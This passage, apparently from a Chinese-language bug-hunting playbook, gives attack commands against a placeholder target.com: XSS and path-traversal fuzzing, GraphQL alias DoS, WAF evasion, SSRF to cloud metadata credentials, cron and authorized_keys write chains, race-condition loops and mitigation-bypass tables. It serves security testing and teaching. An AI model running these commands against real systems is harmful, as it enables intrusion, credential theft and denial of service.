ffuf -w /wordlists/xss.txt:PAY -u "https://target.com/search?q=PAY" -mr '<script|onerror=' -t 20
ffuf -w /wordlists/paths.txt:PAY -u "https://target.com/download?file=PAY" -mr 'root:x:|uid=' -t 20
# 路径变体轰炸：admin/  Admin  ADMIN  admin;.css  admin/.  /%2e/admin  admin%00  admin..;/
ffuf -u https://target.com/FUZZ -w variants.txt -mc all -fs 0
```
过滤技巧：①软 404 泛滥用 `-fs`，先 `-mc all` 跑 20 条看长度分布再定值；②`-fr` 优先于 `-fc`，因为错误页常返回 200；③`-mr` 只留证据，比重定向输出再 grep 省一个数量级时间；④先 `-t 20` 找节奏，确认不封再上 `-t 100`，被 WAF 拦就随机 UA + `-H 'X-Forwarded-For: <random>'`。

### 21. API fuzz
```bash
restler compile --api_spec openapi.json                       # 先编译成状态机
restler fuzz --grammar Compile/grammar.py --settings engine_settings.json --time_budget 1
restler fuzz-lean --grammar Compile/grammar.py --settings engine_settings.json
#  engine_settings.json 关键项：max_combinations=200、fuzzing_target=all、producer_timing_delay=1
schemathesis run openapi.json --base-url https://target.com --checks all \
  --hypothesis-max-examples=100 --workers 4 --report
curl -s https://target.com/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name fields{name}}}}"}' | jq '.data.__schema.types|length'
graphql-cop -t https://target.com/graphql          # 一次性跑全部已知缺陷
graphw00f -d -t https://target.com/graphql | tail -20
clairvoyance https://target.com/graphql -o schema.json -w /wordlists/graphql.txt -i 30
#  {"query":"{ a:__typename b:__typename … }"} 重复 500 次 → 一条请求吃满解析器
```
GraphQL 五个必测点：内省是否开放、单请求批量是否限流、别名重复是否限流、嵌套深度是否限制、`__type(name:)` 是否泄露内部枚举。

### 22. 崩溃分诊
```bash
export ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:symbolize=1:print_stacktrace=1
./target < crash-0001
gdb -q --batch -ex 'set pagination off' -ex 'run < crash-0001' -ex 'bt 12' \
    -ex 'info registers rip rsp rbp rax rdi rsi' -ex 'x/8i $rip-16' -ex 'x/32gx $rsp' --args ./target
```
| ASAN 片段 | 含义 | 下一步 |
|---|---|---|
| `heap-buffer-overflow ... READ of size 8` | 堆读越界 | 只读不写 → 信息泄露价值 |
| `heap-buffer-overflow ... WRITE of size 8` | 堆写越界 | 写入值可控 → 冲控制流 |
| `stack-buffer-overflow` | 栈溢出 | 看 canary 与返回地址距离 |
| `SEGV on unknown address 0x000000000000` | 空指针 | 多数只能 DoS |
| `SEGV ... address 0x41414141` | 指针已可控 | 高价值，进可利用性分析 |
| `global-buffer-overflow` | 全局区越界 | 看相邻全局变量是不是函数指针表 |
| `use-after-free` + `freed by thread` | UAF | 看能否重占同尺寸对象 |

```bash
checksec --file=./target            # PIE / NX / Canary / RELRO / FORTIFY
winchecksec ./target.exe            # CFG / GS / CET / ASLR / DEP
python3 -c "print('A'*100)" > c1; python3 -c "print('B'*100)" > c2   # 换字节看地址是否跟着变
./target < c1 2>&1 | grep -m1 'SEGV\|overflow'; ./target < c2 2>&1 | grep -m1 'SEGV\|overflow'
python3 -c "import sys;sys.stdout.write(__import__('pwn').cyclic(512))" > cyc
gdb -q --batch -ex 'run < cyc' -ex 'info registers rip rsp' ./target && pwn cyclic -l 0x6161616e
```
结论三选一：可控写 + 无 canary/PIE → 直接 ROP；可控写 + 有 PIE → 先找泄露（格式化字符串 / 未初始化读 / 越界读）；只读或长度不可控 → 记 DoS 或信息泄露，别投两天。

## 六、从洞到利用
### 23. 判断可利用性
| 维度 | 要问的问题 | 证据 |
|---|---|---|
| 可控数据 | 我能不能决定写进去的字节 | `A`/`B` 两套输入，崩溃地址随之变 |
| 可控长度 | 我能不能决定写多长 | 逐步加长，崩溃点随长度移动 |
| 可控地址 | 我能不能决定写到哪 | 崩溃地址出现模式值 `0x41414141` |
| 可控时机 | 能重复触发、能抢在释放前 | 竞态能稳定赢，UAF 能重占同尺寸 |

| 缓解 | 绕法入口 |
|---|---|
| ASLR | 信息泄露（读 GOT / 读栈 / 越界读）、32 位暴力、partial overwrite |
| DEP / NX | ROP / JOP / ret2libc / `mprotect` |
| Stack Canary | 泄露 canary；或改不经 canary 的对象（堆、全局、异常处理器） |
| PIE | 泄露基址；或部分覆盖低 12 位 |
| RELRO(full) | 改 `__malloc_hook`/`__free_hook`/`exit_funcs`，不碰 GOT |
| CFG | 只调合法间接调用目标（如 `VirtualProtect` 合法入口） |
| CET / shadow stack | 放弃改返回地址，改数据（函数指针表、虚表、回调注册） |
| FORTIFY_SOURCE | 找 `__*_chk` 覆盖不到的路径 |

Web 侧按"能拿到什么"排：任意读文件 > 任意写文件 > 命令执行（回显）> 命令执行（盲）> SSRF（读云元数据）> SQLi（堆叠写文件）> SQLi（拖库）> 反序列化（有链）> 模板注入 > SSRF（探内网）> 目录遍历（限目录）> 信息泄露 > 反射 XSS > DoS。

### 24. 提权链组合
一个"只能读"加一个"只能写"就是 RCE。

| 场景 | 前半（信息） | 后半（写/执行） | 结果 |
|---|---|---|---|
| Linux Web | 读 `/etc/passwd` `/proc/self/environ` `.env` `id_rsa` | 写 `/var/spool/cron/root`、`authorized_keys`、`/etc/ld.so.preload` | root |
| Java Web | 读 `WEB-INF/web.xml` `application.properties` | 写 JSP 到 webroot、改 log4j 配置 | 应用权限 RCE |
| PHP | `php://filter` 读源码拿密钥/DB 口令 | 写 session 文件、写日志 + LFI 包含 | RCE |
| Windows/IIS | 读 `web.config` `unattend.xml` | 写 `aspx` 到 webroot、写计划任务 XML | SYSTEM / apppool |
| 云上 | SSRF 读 `169.254.169.254/latest/meta-data/iam/security-credentials/` | 用临时凭据调 API 建新角色 | 云账号 |
| K8s | SSRF 或读 `serviceaccount/token` | 调 kubelet、建 pod 挂宿主目录 | 逃逸 |

纪律：①前半只解决"我知道什么"，后半只解决"我能写哪"，两半互不依赖；②每环能单独复现，中间不许有"应该可以"；③组合前确认前后半在同一信任域（同容器 / 同机 / 同套凭据）。

### 25. PoC 最小化与稳定性
```bash
afl-tmin -i crashes/id:000000,sig:11 -o min.crash -- ./target @@       # 二进制最小化
for i in $(seq 1 200); do (curl -s -o /dev/null "https://t/api/redeem?code=X" &) \
  ; curl -s -o /dev/null "https://t/api/redeem?code=X"; done            # 竞态成功率
h2load -n 100 -c 1 -m 20 "https://t/api/redeem?code=X"                  # 单连接多路更稳
docker run --rm -it --platform linux/amd64 vendor/product:1.4.1; uname -a; ldd --version | head -1
```
四条判据：①一个请求能触发就删掉第二个（多步链要写清每步前置状态）；②payload 只留必要字节，能 8 字节触发就不要 200 字节；③去掉无关 header/cookie，只留 `Content-Type` 与认证；④附上"失败时的表现"，证明不是环境碰巧（同请求补丁前 200、补丁后 403）。

## 七、效率与产出
### 26. 时间分配（一天 8 小时有效挖掘，20/40/30/10）
| 阶段 | 占比 | 时长 | 必产出 |
|---|---|---|---|
| 测绘 | 20% | 1.6h | `live.txt` `httpx.json` `urls.withparams.txt` `features.md` |
| 黑盒 | 40% | 3.2h | 每功能点输入点清单 + 盲测记录 + 3~5 个候选 |
| 白盒 | 30% | 2.4h | 污点三元组（每候选一行）+ 源码证据（文件:行） |
| 利用 | 10% | 0.8h | 最小 PoC + 可利用性结论 |

节奏：前 1.6 小时没四个文件不许碰 payload；黑盒每 40 分钟强制换功能点；白盒拿到完整 source→sink 路径就停手转写 PoC；利用超 1.5 小时打不通就降级记录，把时间还给下一轮黑盒。

### 27. 记录模板（每候选一条，字段固定）
```markdown
## [候选-007] 导出功能路径遍历
- 目标：https://target.com
- 入口：GET /api/export?file=report.csv    （认证：普通用户 cookie）
- 输入点类型：query 参数 `file`
- 载荷：`file=../../../../etc/passwd`
- 响应：HTTP 200，body 前 3 行 `root:x:0:0:root:/root:/bin/bash`
- 证据：./evidence/007-passwd.png   ./evidence/007-request.raw
- 影响判断：任意文件读（web 权限）→ 可读 .env 与私钥 → 配写点可 RCE
- 可控性：读，无长度限制；写入路径不可控
- 前置条件：需登录，testuser:Test1234
- 复现命令：curl -s -b 'SESSION=xxx' 'https://target.com/api/export?file=../../../../etc/passwd'
- 版本：1.4.1（静态资源 hash + 响应头判定）
- 已排除误报：`file=report.csv` 正常；`file=../report.csv` 也正常（归一化在服务端之前）
- 下一步：找同目录写点（上传 / 模板 / 日志）组链
- 状态：已确认 / 待白盒验证 / 已排除
```
纪律：①每候选留一行可复制的原始请求，不留"我点了一下"；②"已排除"也记原因，避免下轮重复劳动；③影响写"能拿到什么"，不写"高危/中危"；④版本判定写清方法（响应头 / 静态 hash / 报错页 / 图标 hash）。

## 附录：一页速查
```bash
# 测绘 → 参数 → 盲测
subfinder -d t.com -all -silent | httpx -silent -title -tech-detect -favicon -jarm -json -o h.json
naabu -host t.com -top-ports 1000 -silent | nmap -sV -Pn -iL - --open -oA n
katana -u https://t.com -jc -d 4 -o k.txt; echo t.com | waybackurls | grep '=' >> k.txt
cat k.txt | unfurl -u keys | sort | uniq -c | sort -rn | head -30
arjun -u https://t.com/api/x -m GET,POST; x8 -u 'https://t.com/api?q=1' -w params.txt
cat k.txt | gf sqli | qsreplace 'FUZZ' | ffuf -w - -u 'FUZZ' -mr 'SQL syntax'
interactsh-client -v -o oob.log & curl "https://t.com/fetch?url=http://x.oast.fun/"
# 白盒
semgrep --config=auto --metrics=off ./src; gosec ./...; bandit -r . -ll; njsscan .
grep -rn '\$_\(GET\|POST\)' --include=*.php . | grep -E 'system|exec|eval|include|unserialize'
grep -rn 'getParameter\|@RequestParam' --include=*.java . | grep -E 'exec|lookup|executeQuery'
# 补丁 → fuzz → 分诊
git log -p --since='2024-01-01' -i --grep='cve|security|fix|bypass' > sec.patch
diff -urN v1 v2 > d.diff; git log -S'isValidPath' --oneline --all
export CC=afl-clang-fast AFL_USE_ASAN=1 && ./configure && make
afl-fuzz -i in -o out -m none -t 2000+ -V 3600 -- ./t @@
clang++ -fsanitize=fuzzer,address,undefined harness.cc lib.cc -o fz && ./fz corpus -jobs=8 -workers=8
ASAN_OPTIONS=abort_on_error=1:symbolize=1 ./t < crash
gdb -q --batch -ex 'run < crash' -ex 'bt 12' -ex 'info registers rip rsp' ./t; checksec --file=./t
```
27 条走完一轮，产出的不是"一个洞"，是一条能重复跑的产线。下一轮换目标，从第一节第 4 条的 30 分钟清单重新开始。
